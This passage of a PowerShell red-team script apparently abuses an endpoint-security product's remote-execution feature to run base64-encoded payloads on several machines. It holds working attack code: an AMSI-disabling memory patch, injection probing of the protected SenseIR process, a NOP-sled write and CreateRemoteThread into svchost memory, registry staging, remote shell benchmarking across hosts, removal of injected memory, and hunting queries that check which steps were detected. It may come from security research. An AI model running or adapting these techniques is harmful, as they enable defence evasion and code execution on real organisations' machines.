[DllImport("kernel32.dll",SetLastError=true)] public static extern bool DuplicateHandle(IntPtr hSrc, IntPtr hSrcHandle, IntPtr hTgt, out IntPtr hTgtHandle, uint access, bool inherit, uint opts);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr start, IntPtr p, uint f, out int tid);
[DllImport("kernel32.dll",SetLastError=true)] public static extern uint QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, IntPtr dwData);
[DllImport("ntdll.dll")] public static extern int NtWriteVirtualMemory(IntPtr h, IntPtr a, byte[] buf, uint len, out uint written);
[DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "NT_8A7" -Namespace "Win32_NT_8A7" -PassThru

    $senseIR = Get-Process SenseIR -ErrorAction SilentlyContinue
    if (-not $senseIR) { $out += "  SenseIR NOT FOUND`n"; Write-Output $out; return }
    $out += "  SenseIR: PID=$($senseIR.Id) WS=$([math]::Round($senseIR.WorkingSet64/1MB))MB Threads=$($senseIR.Threads.Count)`n"

    # Test EVERY access right individually
    $accessRights = @(
        @{Name='VM_WRITE';        Val=0x0020},
        @{Name='VM_READ';         Val=0x0010},
        @{Name='VM_OPERATION';    Val=0x0008},
        @{Name='CREATE_THREAD';   Val=0x0002},
        @{Name='DUP_HANDLE';      Val=0x0040},
        @{Name='SET_INFORMATION';  Val=0x0200},
        @{Name='SET_QUOTA';        Val=0x0100},
        @{Name='SUSPEND_RESUME';   Val=0x0800},
        @{Name='TERMINATE';        Val=0x0001},
        @{Name='QUERY_INFO';       Val=0x0400},
        @{Name='QUERY_LIMITED';    Val=0x1000}
    )
    foreach ($ar in $accessRights) {
        $hTest = $nt::OpenProcess($ar.Val, $false, $senseIR.Id)
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $status = if ($hTest -ne [IntPtr]::Zero) { "GRANTED" } else { "DENIED(err=$err)" }
        $out += "  $($ar.Name)(0x$($ar.Val.ToString('X4'))): $status`n"
        if ($hTest -ne [IntPtr]::Zero) { $nt::CloseHandle($hTest) | Out-Null }
    }

    # Try DuplicateHandle: get handle to SenseIR with elevated rights
    $hSR = $nt::OpenProcess(0x0040, $false, $senseIR.Id)  # DUP_HANDLE
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  DUPHANDLE_OPEN: $(if($hSR-ne[IntPtr]::Zero){'handle='+$hSR}else{'DENIED err='+$err})`n"
    if ($hSR -ne [IntPtr]::Zero) {
        $duped = [IntPtr]::Zero
        $dupOk = $nt::DuplicateHandle($hSR, [IntPtr](2), $nt::GetCurrentProcess(), [ref]$duped, 0x1FFFFF, $false, 0)
        $out += "  DUPHANDLE_RESULT: ok=$dupOk handle=$duped err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
        if ($duped -ne [IntPtr]::Zero) { $nt::CloseHandle($duped) | Out-Null }
        $nt::CloseHandle($hSR) | Out-Null
    }

    # Try NtWriteVirtualMemory directly on SenseIR (bypass kernel32 wrapper)
    $hSR2 = $nt::OpenProcess(0x0800, $false, $senseIR.Id)  # SUSPEND_RESUME (we have this)
    if ($hSR2 -ne [IntPtr]::Zero) {
        $testBuf = [byte[]](0x90, 0x90, 0x90, 0xC3)
        $ntWritten = [uint32]0
        $ntStatus = $nt::NtWriteVirtualMemory($hSR2, [IntPtr]::new(0x7FFE0000), $testBuf, 4, [ref]$ntWritten)
        $out += "  NtWriteVirtualMemory(SenseIR): NTSTATUS=0x$($ntStatus.ToString('X8')) written=$ntWritten`n"
        $nt::CloseHandle($hSR2) | Out-Null
    }

    # Try APC injection on SenseIR threads
    $out += "  APC_ATTEMPTS on SenseIR threads:`n"
    foreach ($t in $senseIR.Threads | Select-Object -First 5) {
        $hThread = $nt::OpenThread(0x0010, $false, $t.Id)  # THREAD_SET_CONTEXT
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $out += "    TID=$($t.Id): OpenThread=$(if($hThread-ne[IntPtr]::Zero){'OK'}else{'DENIED err='+$err})`n"
        if ($hThread -ne [IntPtr]::Zero) {
            # Don't actually queue APC — just prove we CAN open the thread
            $nt::CloseHandle($hThread) | Out-Null
        }
    }

    $out += "  VERDICT: PPL blocks memory write/CRT — use breakaway to svchost instead`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P8_A7_SENSEIR_DEEP" $ws2 "st3_b64exec.ps1" $senseir_deep 300
Start-Sleep -Seconds 15

# P8_A8: Cross-session memory reuse
# In SECOND session: write NEW code to previously allocated memory in svchost, CRT again
$mem_reuse = Encode-B64 @'
$out = "=== CROSS-SESSION MEMORY REUSE ===`n"
$out += "  REUSE_PID=$PID (new session)`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_8A8" -Namespace "Win32_8A8" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $rw = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr start, IntPtr p, uint f, out int tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, out uint code);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "RW_8A8" -Namespace "Win32_RW_8A8" -PassThru

    $breakPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakPID
    $breakAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakAddr
    $breakProc = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakProc

    if (-not $breakPID -or -not $breakAddr) {
        $out += "  NO_BREAKAWAY_DATA — checking beacon instead`n"
        $breakPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconPID
        $breakAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconAddr
        $breakProc = "svchost(beacon)"
    }

    $out += "  TARGET: proc=$breakProc pid=$breakPID addr=0x$([Convert]::ToString($breakAddr, 16).ToUpper())`n"

    if ($breakPID -and $breakAddr) {
        $proc = Get-Process -Id $breakPID -ErrorAction SilentlyContinue
        $out += "  HOST: $(if($proc){'ALIVE '+$proc.ProcessName+' WS='+[math]::Round($proc.WorkingSet64/1MB)+'MB'}else{'DEAD'})`n"

        if ($proc) {
            $hProc = $rw::OpenProcess(0x1FFFFF, $false, $breakPID)
            if ($hProc -ne [IntPtr]::Zero) {
                # Read current memory contents (should be our old marker)
                $readBuf = New-Object byte[] 256
                $rd = 0
                $rw::ReadProcessMemory($hProc, [IntPtr]$breakAddr, $readBuf, 256, [ref]$rd) | Out-Null
                $oldStr = [System.Text.Encoding]::UTF8.GetString($readBuf, 0, [Math]::Min(64, $rd)) -replace '[^\x20-\x7E]',''
                $out += "  OLD_CONTENT: $oldStr`n"

                # Write NEW code: mov eax, 0xCAFEBABE; ret
                $newCode = New-Object byte[] 256
                for ($i = 0; $i -lt 200; $i++) { $newCode[$i] = 0x90 }  # NOP sled
                $newCode[200] = 0xB8; $newCode[201] = 0xBE; $newCode[202] = 0xBA; $newCode[203] = 0xFE; $newCode[204] = 0xCA  # mov eax, 0xCAFEBABE
                $newCode[205] = 0xC3  # ret
                $newMarker = [System.Text.Encoding]::UTF8.GetBytes("REUSED_$(Get-Date -f s)_PID=$PID")
                [Array]::Copy($newMarker, 0, $newCode, 208, [Math]::Min($newMarker.Length, 48))

                $written = 0
                $writeOk = $rw::WriteProcessMemory($hProc, [IntPtr]$breakAddr, $newCode, $newCode.Length, [ref]$written)
                $out += "  REWRITE: ok=$writeOk written=$written`n"

                if ($writeOk) {
                    # CRT with the NEW code at the SAME address
                    $tid = 0
                    $hThread = $rw::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, [IntPtr]$breakAddr, [IntPtr]::Zero, 0, [ref]$tid)
                    $out += "  NEW_CRT: thread=$hThread tid=$tid`n"

                    if ($hThread -ne [IntPtr]::Zero) {
                        $rw::WaitForSingleObject($hThread, 5000) | Out-Null
                        $exitCode = [uint32]0
                        $rw::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
                        $out += "  EXIT_CODE: 0x$($exitCode.ToString('X8')) $(if($exitCode-eq0xCAFEBABE){'*** CAFEBABE MATCH — CROSS-SESSION CODE REUSE CONFIRMED ***'}else{'mismatch'})`n"
                        $rw::CloseHandle($hThread) | Out-Null
                    }
                }

                # Verify new marker was written
                $verBuf = New-Object byte[] 256
                $vr = 0
                $rw::ReadProcessMemory($hProc, [IntPtr]$breakAddr, $verBuf, 256, [ref]$vr) | Out-Null
                $newStr = [System.Text.Encoding]::UTF8.GetString($verBuf, 208, [Math]::Min(48, $vr - 208)) -replace '[^\x20-\x7E]',''
                $out += "  NEW_MARKER: $newStr`n"

                $rw::CloseHandle($hProc) | Out-Null
            }
        }
    }
    $out += "  CONCEPT: reuse_allocated_RWX_for_arbitrary_code_across_sessions`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P8_A8_MEM_REUSE" $ws2 "st3_b64exec.ps1" $mem_reuse 300
Start-Sleep -Seconds 15

Write-Output "PHASE 8 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 9: EXTENDED ARGS STRESS + INTERACTIVE SHELL
# ============================================================
Write-Output "`n=== PHASE 9: ARGS STRESS + INTERACTIVE SHELL ==="

# P9_A1: Args with Unicode characters
Run-Test "P9_A1_UNICODE_ARGS" $ws2 "st3_argsforbidden.ps1" 'Write-Output "UNICODE:`u{2603}`u{2764}`u{1F4A9} HOST=$(hostname)"'
Start-Sleep -Seconds 12

# P9_A2: Args with backtick escape sequences
Run-Test "P9_A2_BACKTICK_ARGS" $ws2 "st3_argsforbidden.ps1" 'Write-Output "TAB:`tNEWLINE:`nCR:`rNULL:`0END"'
Start-Sleep -Seconds 12

# P9_A3: Args multi-statement chain (max we can fit)
$multiStmt = '$a=1;$b=2;$c=$a+$b;$d="$(hostname)";$e=(Get-Date -f s);$f=(whoami);Write-Output "CHAIN:a=$a b=$b c=$c host=$d time=$e user=$f PID=$PID"'
Run-Test "P9_A3_MULTI_STMT" $ws2 "st3_argsforbidden.ps1" $multiStmt
Start-Sleep -Seconds 12

# P9_A4: Args with PowerShell special variables
Run-Test "P9_A4_SPECIAL_VARS" $ws2 "st3_argsforbidden.ps1" 'Write-Output "PID=$PID HOST=$($env:COMPUTERNAME) USER=$($env:USERNAME) NULL=$null TRUE=$true FALSE=$false ARGS_COUNT=$($args.Count)"'
Start-Sleep -Seconds 12

# P9_A5: Args with hashtable + array (complex data structures)
Run-Test "P9_A5_COMPLEX_DATA" $ws2 "st3_argsforbidden.ps1" '$h=@{};$h["x"]="y";$a=@(1,2,3);Write-Output "HASH=$($h["x"]) ARRAY=$($a -join ",")"'
Start-Sleep -Seconds 12

# P9_A6: B64 executor with maximum complexity payload
$max_complex = Encode-B64 @'
$out = "=== MAX COMPLEXITY PAYLOAD ===`n"
# Chain every proven technique in one payload
$out += "  USER: $(whoami)`n"
$out += "  HOST: $(hostname)`n"
$out += "  PID: $PID`n"
$out += "  LANG: $($ExecutionContext.SessionState.LanguageMode)`n"
$out += "  OS: $([Environment]::OSVersion.VersionString)`n"
$out += "  PROCS: $((Get-Process).Count)`n"
$out += "  DRIVES: $(Get-PSDrive -PSProvider FileSystem | % { "$($_.Name):$($_.Used/1GB)GB" } | Join-String -Separator ' ')`n"
$h = @{}; $h['a'] = 1; $h['b'] = 2
$arr = 1..5 | ForEach-Object { $_ * 2 }
$out += "  HASH: $($h.Keys -join ',')`n"
$out += "  ARRAY: $($arr -join ',')`n"
# Test IEX inside B64
$rez = IEX 'Get-Date -Format "yyyy-MM-dd HH:mm:ss"'
$out += "  IEX_DATE: $rez`n"
# Test ScriptBlock
$sb = [ScriptBlock]::Create('$env:COMPUTERNAME + "_" + $PID')
$out += "  SCRIPTBLOCK: $(& $sb)`n"
$out += "  PIPES: $(Get-ChildItem \\.\pipe\ -ErrorAction SilentlyContinue | Measure-Object | Select -Expand Count) named pipes`n"
$out += "  NET_ADAPTERS: $(Get-NetAdapter -ErrorAction SilentlyContinue | Select -First 3 | % { "$($_.Name)=$($_.Status)" } | Join-String -Separator ' ')`n"
$out += "  STATUS=FULL_COMPLEXITY_SUCCESS`n"
Write-Output $out
'@
Run-Test "P9_A6_MAX_COMPLEX" $ws2 "st3_b64exec.ps1" $max_complex
Start-Sleep -Seconds 12

# P9_A7: Interactive shell speed benchmark
# 3-command loop measuring round-trip latency
$t0 = Get-Date
$shell_cmd1 = Encode-B64 @'
$out = "SHELL_BENCH_1:`n"
$sw = [Diagnostics.Stopwatch]::StartNew()
$out += "  USER: $(whoami)`n"
$out += "  PID: $PID`n"
$out += "  EXEC_MS: $($sw.ElapsedMilliseconds)`n"
$out += "  TIMESTAMP: $(Get-Date -Format 'HH:mm:ss.fff')`n"
# Store state for next command
Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "ShellBenchPID1" -Value $PID -Type DWord -Force -ErrorAction SilentlyContinue
Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "ShellBenchTS1" -Value (Get-Date -Format 'HH:mm:ss.fff') -Force -ErrorAction SilentlyContinue
Write-Output $out
'@
Run-Test "P9_A7_SHELL_CMD1" $ws2 "st3_b64exec.ps1" $shell_cmd1
$t1 = Get-Date
Start-Sleep -Seconds 10  # Minimal wait for speed test

$shell_cmd2 = Encode-B64 @'
$out = "SHELL_BENCH_2:`n"
$prevPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchPID1
$prevTS = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchTS1
$out += "  PREV_PID: $prevPID`n"
$out += "  PREV_TS: $prevTS`n"
$out += "  NEW_PID: $PID`n"
$out += "  NEW_TS: $(Get-Date -Format 'HH:mm:ss.fff')`n"
$out += "  PID_CHANGED: $($PID -ne $prevPID)`n"
# Compute: list all services with status
$svcs = Get-Service | Where-Object { $_.Status -eq 'Running' } | Measure-Object
$out += "  RUNNING_SERVICES: $($svcs.Count)`n"
Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "ShellBenchPID2" -Value $PID -Type DWord -Force -ErrorAction SilentlyContinue
Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "ShellBenchTS2" -Value (Get-Date -Format 'HH:mm:ss.fff') -Force -ErrorAction SilentlyContinue
Write-Output $out
'@
Run-Test "P9_A7_SHELL_CMD2" $ws2 "st3_b64exec.ps1" $shell_cmd2
$t2 = Get-Date
Start-Sleep -Seconds 10

$shell_cmd3 = Encode-B64 @'
$out = "SHELL_BENCH_3:`n"
$pid1 = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchPID1
$pid2 = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchPID2
$ts1 = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchTS1
$ts2 = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchTS2
$out += "  PID_CHAIN: $pid1 -> $pid2 -> $PID`n"
$out += "  TS_CHAIN: $ts1 -> $ts2 -> $(Get-Date -Format 'HH:mm:ss.fff')`n"
$out += "  ALL_DIFFERENT: $($pid1 -ne $pid2 -and $pid2 -ne $PID)`n"
# System state command
$cpu = Get-WmiObject Win32_Processor -ErrorAction SilentlyContinue | Select -First 1
$out += "  CPU: $($cpu.Name) Load=$($cpu.LoadPercentage)%`n"
$mem = Get-WmiObject Win32_OperatingSystem
$out += "  MEM: Free=$([math]::Round($mem.FreePhysicalMemory/1MB,1))GB Total=$([math]::Round($mem.TotalVisibleMemorySize/1MB,1))GB`n"
# Cleanup
Remove-ItemProperty "HKLM:\SOFTWARE\Iter14" -Name "ShellBench*" -Force -ErrorAction SilentlyContinue
$out += "  CLEANUP: done`n"
$out += "  STATUS=INTERACTIVE_SHELL_3CMD_COMPLETE`n"
Write-Output $out
'@
Run-Test "P9_A7_SHELL_CMD3" $ws2 "st3_b64exec.ps1" $shell_cmd3
$t3 = Get-Date
$latency1 = ($t1 - $t0).TotalSeconds
$latency2 = ($t2 - $t1).TotalSeconds
$latency3 = ($t3 - $t2).TotalSeconds
Write-Output "[SHELL_BENCH] Latencies: cmd1=${latency1}s cmd2=${latency2}s cmd3=${latency3}s total=$([math]::Round(($t3-$t0).TotalSeconds))s"
Start-Sleep -Seconds 10

# P9_A8: Interactive shell via DIRECT ARGS exec (st3_argsforbidden.ps1 — no B64 encoding)
# This is the fastest possible shell: raw PowerShell in Args, no base64 overhead
$directT0 = Get-Date
Run-Test "P9_A8_DIRECT_CMD1" $ws2 "st3_argsforbidden.ps1" 'Write-Output "D_CMD1: USER=$(whoami) HOST=$(hostname) PID=$PID TS=$(Get-Date -f HH:mm:ss.fff)"'
$directT1 = Get-Date
Start-Sleep -Seconds 8  # Minimal spacing for speed

Run-Test "P9_A8_DIRECT_CMD2" $ws2 "st3_argsforbidden.ps1" '$prev=(Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).ShellBenchPID1; Write-Output "D_CMD2: PREV=$prev NEW_PID=$PID PROCS=$((Get-Process).Count) TS=$(Get-Date -f HH:mm:ss.fff)"'
$directT2 = Get-Date
Start-Sleep -Seconds 8

Run-Test "P9_A8_DIRECT_CMD3" $ws2 "st3_argsforbidden.ps1" 'Write-Output "D_CMD3: FINAL PID=$PID MEM=$([math]::Round((Get-Process -Id $PID).WS/1MB))MB TS=$(Get-Date -f HH:mm:ss.fff)"'
$directT3 = Get-Date
$dLatency1 = [math]::Round(($directT1 - $directT0).TotalSeconds, 1)
$dLatency2 = [math]::Round(($directT2 - $directT1).TotalSeconds, 1)
$dLatency3 = [math]::Round(($directT3 - $directT2).TotalSeconds, 1)
Write-Output "[DIRECT_SHELL] Latencies: cmd1=${dLatency1}s cmd2=${dLatency2}s cmd3=${dLatency3}s total=$([math]::Round(($directT3-$directT0).TotalSeconds))s"
Start-Sleep -Seconds 10

# P9_A9: Multi-machine simultaneous exec
$multi_ws2 = Encode-B64 'Write-Output "MULTI_WS2: $(hostname) PID=$PID $(Get-Date -f s)"'
$multi_ws4 = Encode-B64 'Write-Output "MULTI_WS4: $(hostname) PID=$PID $(Get-Date -f s)"'
$multi_fs1 = Encode-B64 'Write-Output "MULTI_FS1: $(hostname) PID=$PID $(Get-Date -f s)"'

# Submit all 3 as fast as possible (no sleep between)
Ensure-Token
$sub_ws2 = Submit-LR -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $multi_ws2 -comment "iter14b_multi_ws2"
$sub_ws4 = Submit-LR -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $multi_ws4 -comment "iter14b_multi_ws4"
$sub_fs1 = Submit-LR -machineId $fs1 -scriptName "st3_b64exec.ps1" -args_val $multi_fs1 -comment "iter14b_multi_fs1"
Write-Output "[P9_A9_MULTI] Submitted ws2=$($sub_ws2.Success) ws4=$($sub_ws4.Success) fs1=$($sub_fs1.Success)"

# Wait for all 3
$multiResults = @{}
foreach ($item in @(@{Name='ws2';Sub=$sub_ws2;Id=$ws2}, @{Name='ws4';Sub=$sub_ws4;Id=$ws4}, @{Name='fs1';Sub=$sub_fs1;Id=$fs1})) {
    if ($item.Sub.Success) {
        $final = Wait-LRResult -actionId $item.Sub.Response.id -timeoutSec 180
        $output = Get-LROutput -actionId $item.Sub.Response.id
        $multiResults[$item.Name] = @{ Status = $final.status; Output = $output }
        Write-Output "[P9_A9] $($item.Name): $($final.status)"
    } else {
        $multiResults[$item.Name] = @{ Status = 'SUBMIT_FAIL'; Output = $item.Sub.Error }
    }
}
$results["P9_A9_MULTI_WS2"] = @{ Status = $multiResults['ws2'].Status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $multiResults['ws2'].Output }
$results["P9_A9_MULTI_WS4"] = @{ Status = $multiResults['ws4'].Status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $multiResults['ws4'].Output }
$results["P9_A9_MULTI_FS1"] = @{ Status = $multiResults['fs1'].Status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $multiResults['fs1'].Output }
Start-Sleep -Seconds 15

# P9_A10: Breakaway + beacon cleanup
$final_cleanup = Encode-B64 @'
$out = "=== FINAL CLEANUP ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_9A9" -Namespace "Win32_9A9" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $fr = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "FR_9A9" -Namespace "Win32_FR_9A9" -PassThru

    # Free beacon memory
    $beaconAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconAddr
    $beaconPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BeaconPID
    if ($beaconAddr -and $beaconPID) {
        $proc = Get-Process -Id $beaconPID -ErrorAction SilentlyContinue
        if ($proc) {
            $hProc = $fr::OpenProcess(0x1FFFFF, $false, $beaconPID)
            if ($hProc -ne [IntPtr]::Zero) {
                $fr::VirtualFreeEx($hProc, [IntPtr]$beaconAddr, 0, 0x8000) | Out-Null
                $fr::CloseHandle($hProc) | Out-Null
                $out += "  BEACON_FREED: pid=$beaconPID`n"
            }
        }
    }

    # Free breakaway memory
    $breakAddr = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakAddr
    $breakPID = (Get-ItemProperty "HKLM:\SOFTWARE\Iter14" -ErrorAction SilentlyContinue).BreakPID
    if ($breakAddr -and $breakPID) {
        $proc = Get-Process -Id $breakPID -ErrorAction SilentlyContinue
        if ($proc) {
            $hProc = $fr::OpenProcess(0x1FFFFF, $false, $breakPID)
            if ($hProc -ne [IntPtr]::Zero) {
                $fr::VirtualFreeEx($hProc, [IntPtr]$breakAddr, 0, 0x8000) | Out-Null
                $fr::CloseHandle($hProc) | Out-Null
                $out += "  BREAKAWAY_FREED: pid=$breakPID`n"
            }
        }
    }

    # Remove all registry keys
    Remove-Item "HKLM:\SOFTWARE\Iter14" -Recurse -Force -ErrorAction SilentlyContinue
    $out += "  REGISTRY: cleaned`n"
    $out += "  STATUS=ALL_CLEANED`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P9_A10_CLEANUP" $ws2 "st3_b64exec.ps1" $final_cleanup
Start-Sleep -Seconds 10

Write-Output "PHASE 9 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 10: FINAL AH AUDIT (what did phases 8-9 generate?)
# ============================================================
Write-Output "`n=== PHASE 10: FINAL AH AUDIT ==="

Run-AH "P10_A1_INJECTION_EVENTS" @"
DeviceEvents
| where Timestamp > ago(2h)
| where ActionType in ("CreateRemoteThreadApiCall","NtAllocateVirtualMemory","QueueUserApcRemoteApiCall")
| project Timestamp, DeviceName, ActionType, InitiatingProcessFileName, FileName, ProcessCommandLine=substring(ProcessCommandLine,0,100)
| order by Timestamp desc
| take 30
"@
Start-Sleep -Seconds 5

Run-AH "P10_A2_FILE_WRITES" @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where FolderPath contains "Defender" or FolderPath contains "Windows Defender"
| where ActionType == "FileCreated" or ActionType == "FileModified"
| project Timestamp, DeviceName, ActionType, FolderPath, InitiatingProcessFileName
| order by Timestamp desc
| take 20
"@
Start-Sleep -Seconds 5

Run-AH "P10_A3_ALL_ALERTS" @"
AlertInfo
| where Timestamp > ago(2h)
| join kind=leftouter AlertEvidence on AlertId
| project Timestamp, Title, Category, Severity, AttackTechniques, DeviceName
| order by Timestamp desc
| take 30
"@
Start-Sleep -Seconds 5

Write-Output "PHASE 10 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# SUMMARY + SAVE
# ============================================================
Write-Output "`n=== ITER14B SUMMARY ==="
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$totalTests = $results.Count
$succeeded = ($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$failed = ($results.Values | Where-Object { $_.Status -in @('Failed','SUBMIT_FAIL','FAIL') }).Count
$httpOk = ($results.Values | Where-Object { $_.Status -match 'HTTP_20' }).Count
$httpErr = ($results.Values | Where-Object { $_.Status -match 'HTTP_[45]' }).Count
$other = $totalTests - $succeeded - $failed - $httpOk - $httpErr

Write-Output "TOTAL: $totalTests tests"
Write-Output "  SUCCEEDED: $succeeded"
Write-Output "  HTTP_OK: $httpOk"
Write-Output "  FAILED: $failed"
Write-Output "  HTTP_ERR: $httpErr"
Write-Output "  OTHER: $other"

Write-Output "`n--- DETAILED RESULTS ---"
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Output "`n[$key] STATUS=$($r.Status) TIME=$($r.Timestamp)"
    $outText = if ($r.Output.Length -gt 2000) { $r.Output.Substring(0, 2000) + "...(truncated)" } else { $r.Output }
    Write-Output $outText
}

# Save results
$resultsPath = "C:\Users\akefa\.claude\plans\iter14b_results.txt"
$sb = [System.Text.StringBuilder]::new()
$sb.AppendLine("=== ITER14B RESULTS ===") | Out-Null
$sb.AppendLine("Generated: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')") | Out-Null
$sb.AppendLine("Total: $totalTests Succeeded: $succeeded Failed: $failed HTTP_OK: $httpOk HTTP_ERR: $httpErr") | Out-Null
$sb.AppendLine("") | Out-Null
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    $sb.AppendLine("=== $key === STATUS=$($r.Status) TIME=$($r.Timestamp)") | Out-Null
    $sb.AppendLine($r.Output) | Out-Null
    $sb.AppendLine("") | Out-Null
}
$sb.ToString() | Out-File -FilePath $resultsPath -Encoding UTF8
Write-Output "`nResults saved to $resultsPath"
Write-Output "=== ITER14B COMPLETE ==="
